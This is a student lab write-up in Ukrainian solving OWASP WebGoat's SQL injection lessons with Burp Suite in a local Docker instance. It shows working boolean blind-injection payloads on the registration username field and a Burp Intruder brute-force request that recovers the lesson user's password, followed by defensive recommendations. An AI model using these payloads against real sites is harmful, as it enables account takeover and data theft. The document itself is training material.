# 💉 Практична робота: OWASP A03 Injection — SQL Injection (WebGoat + Burp Suite)

Виконання завдання [A03InjectionSQLintro.md](https://github.com/dimdimuzun/CS-practice/blob/main/SQLInjections/A03InjectionSQLintro.md)
у навчальному середовищі **OWASP WebGoat** за допомогою **Burp Suite**.

## 📝 Короткий огляд

**Injection** (A03, OWASP Top 10) — клас вразливостей, коли застосунок підставляє дані
користувача безпосередньо в інтерпретовану команду. Найвідоміший приклад — **SQL-ін'єкція
(SQLi)**: ввід потрапляє прямо в текст SQL-запиту, і зловмисник може змінити його логіку —
прочитати, змінити чи видалити дані, обійти автентифікацію.

У цій роботі, крім базового уроку (DML/DDL/DCL), виконано **advanced**-урок із **сліпою
(blind) булевою SQL-ін'єкцією**: сервер не повертає дані напряму, але по-різному реагує на
істинну й хибну умову. Ця різниця («оракул») дозволяє посимвольно відновити чужий пароль.

## 🎯 Ціль задачі

**Залогінитися як користувач `Tom`.** Прямого пароля немає, тому ціль — через SQL-ін'єкцію
у вразливому полі **username** на формі реєстрації визначити довжину пароля Tom і
**посимвольно відновити сам пароль**, після чого увійти під його обліковим записом.

---

## ⚙️ Середовище

| Компонент | Значення / примітка |
|-----------|---------------------|
| ОС | Kali Linux (VirtualBox) |
| Контейнер | OWASP WebGoat у Docker, `http://127.0.0.1:8080/WebGoat` |
| Користувач WebGoat | `student` |
| Урок | `(A3) Injection → SQL Injection (intro)` та `SQL Injection (advanced)` |
| Інструмент | Burp Suite Community Edition (Proxy, Intruder → Cluster bomb) |
| Браузер | Firefox / Chromium |

---

## 🧩 Частина 1. SQL Injection (intro)

Базовий урок пройдено повністю (усі 13 кроків зелені). Він демонструє, як через ін'єкцію
SQL-команд різних категорій порушується тріада **CIA** (конфіденційність, цілісність,
доступність):

| Категорія | Команди | Загроза при ін'єкції |
|-----------|---------|----------------------|
| **DML** (маніпулювання даними) | `SELECT`, `INSERT`, `UPDATE`, `DELETE` | крадіжка (`SELECT`), підміна (`UPDATE`), знищення (`DELETE`) даних |
| **DDL** (визначення даних) | `CREATE`, `ALTER`, `DROP` | зміна/видалення структури таблиць |
| **DCL** (керування доступом) | `GRANT`, `REVOKE` | захоплення прав, блокування адміністратора |

![WebGoat: урок SQL Injection (intro) пройдено](sql-injection/Screenshot%202026-12-13%20at%2019.53.19.png)

---

## 🧩 Частина 2. SQL Injection (advanced) — захоплення облікового запису Tom

Завдання уроку: **«Goal: Can you log in as Tom?»**. Атакуємо форму **REGISTER**: поле
`username_reg` підставляється в SQL-запит без екранування, тож туди можна дописати власну
умову. Запит реєстрації — `PUT /WebGoat/SqlInjectionAdvanced/register`.

### 1️⃣ Підтвердження вразливості (булевий оракул)

Застосунок по-різному реагує залежно від істинності дописаної умови:

| Ввід у `username` | Умова | Відповідь сервера | Висновок |
|-------------------|-------|-------------------|----------|
| `tom' and 1=0; --` | хибна | **«User … created»** | такого користувача нема → створено |
| `tom' and 1=1; --` | істинна | **«… already exists»** | збіг з наявним `tom` |

```
tom' and 1=0; --   →  User tom' and 1=0; -- created, please proceed to the login page.
tom' and 1=1; --   →  User tom' and 1=1; -- already exists please try to register with a different username.
```

![tom' and 1=0 → created](sql-injection/Screenshot%202026-12-13%20at%2019.54.38.png)
![tom' and 1=1 → already exists](sql-injection/Screenshot%202026-12-13%20at%2019.54.46.png)

Отже маємо **булевий оракул**: `already exists` = умова **істинна**, `created` = умова **хибна**.

### 2️⃣ Визначення довжини пароля

```sql
tom' and length(password) = 23; --
```

→ **«already exists»** — умова істинна, тобто **довжина пароля Tom = 23 символи**.

![length(password) = 23 → already exists](sql-injection/Screenshot%202026-12-13%20at%2019.55.36.png)

### 3️⃣ Принцип посимвольного відновлення

Кожен символ перевіряємо функцією `substring()`:

```sql
tom' AND substring(password,<позиція>,1)='<символ>';--
```

Якщо символ **збігається** → `already exists`; якщо ні → `created`. Ручна перевірка першого
символу на `'a'` повернула `created` — отже перший символ **не** `a`:

![substring(password,1,1)='a' → created](sql-injection/Screenshot%202026-12-13%20at%2019.55.55.png)

Перебирати всі 23 позиції × 36 символів вручну довго, тому автоматизуємо це в Burp Intruder.

### 4️⃣ Автоматизація: Burp Intruder → Cluster bomb

Запит реєстрації відправлено в Intruder; тип атаки — **Cluster bomb** (повний перебір двох
незалежних позицій). У тіло запиту додано дві payload-позиції:

```
username_reg=tom'+AND+substring(password,§1§,1)='§a§'+--&email_reg=...&password_reg=student&confirm_password_reg=student
```

| Позиція | Payload type | Значення |
|---------|--------------|----------|
| **1** — номер символу | Numbers | послідовно **1–23** |
| **2** — символ-кандидат | Brute forcer | charset `abcdefghijklmnopqrstuvwxyz0123456789`, довжина 1 |

Разом **23 × 36 = 828** запитів.

![Intruder Cluster bomb: позиція 1 — Numbers 1–23](sql-injection/Screenshot%202026-12-13%20at%2019.57.35.png)
![Intruder Cluster bomb: позиція 2 — Brute forcer a-z0-9](sql-injection/Screenshot%202026-12-13%20at%2019.57.51.png)

### 5️⃣ Аналіз результатів

Збіг символу видно за **довжиною відповіді**: вдалі (`already exists`) мають **Length 450**,
тоді як хибні (`created`) — **427**. Фільтруємо результати за довжиною й зчитуємо символи.

Наприклад, запит №7 (`substring(password,7,1)='a'`) → **Length 450**, відповідь:

```
"User tom' AND substring(password,7,1)='a' -- already exists ..."
```

тобто **7-й символ пароля = `a`** (`thisis` + **a** + …).

![Результати Intruder: збіг = Length 450](sql-injection/Screenshot%202026-12-13%20at%2019.58.02.png)
![Запит №7: substring(...,7,1)='a' → already exists, Length 450](sql-injection/Screenshot%202026-12-13%20at%2019.58.13.png)

Зібравши всі позиції, відновлюємо пароль Tom:

> 🔑 **`thisisasecretfortomonly`**

Із цим паролем на вкладці **LOGIN** успішно виконується вхід як **Tom** — ціль досягнуто.

### ✅ Квіз advanced-уроку

Фінальний крок уроку — квіз; відповіді підтверджено (зелений фон), урок позначено галочкою:

- **Q1.** Різниця prepared statement і statement → *«statement містить фактичні значення, а
  prepared statement використовує placeholder-и»*.
- **Q2.** Символ-placeholder для змінних → **`?`**.

![Квіз SQL Injection (advanced) — відповіді правильні](sql-injection/Screenshot%202026-12-13%20at%2019.49.09.png)

---

## 📌 Висновок

Форма реєстрації WebGoat підставляє поле `username` безпосередньо в SQL-запит, що дає
класичну **SQL-ін'єкцію**. Хоча запит не повертає даних напряму, різні повідомлення
(`created` / `already exists`) утворюють **булевий оракул**. Через `length()` + `substring()`
і автоматизований перебір у Burp Intruder (Cluster bomb) вдалося відновити пароль іншого
користувача (`thisisasecretfortomonly`) і залогінитися як Tom — попри те, що пароль ніде не
відображався. Навіть обмеження швидкості у Burp Community (throttle ~200 мс) не завадило: усього
828 запитів.

### 🛡️ Рекомендації щодо захисту

| Проблема | Захід |
|----------|-------|
| Конкатенація вводу в SQL | **Параметризовані запити / prepared statements** (`?`-плейсхолдери), ORM |
| Довіра до вводу | Валідація та allow-list дозволених символів для `username` |
| Булевий оракул у відповідях | Однакові, нейтральні повідомлення (не розкривати, існує користувач чи ні) |
| Масовий перебір (Intruder) | Rate limiting, CAPTCHA, блокування/алерти, WAF |
| Надмірні права БД-акаунта | Принцип найменших привілеїв для облікового запису застосунку до БД |
| Витік через повідомлення/помилки | Логувати деталі на сервері, користувачу — узагальнені відповіді |
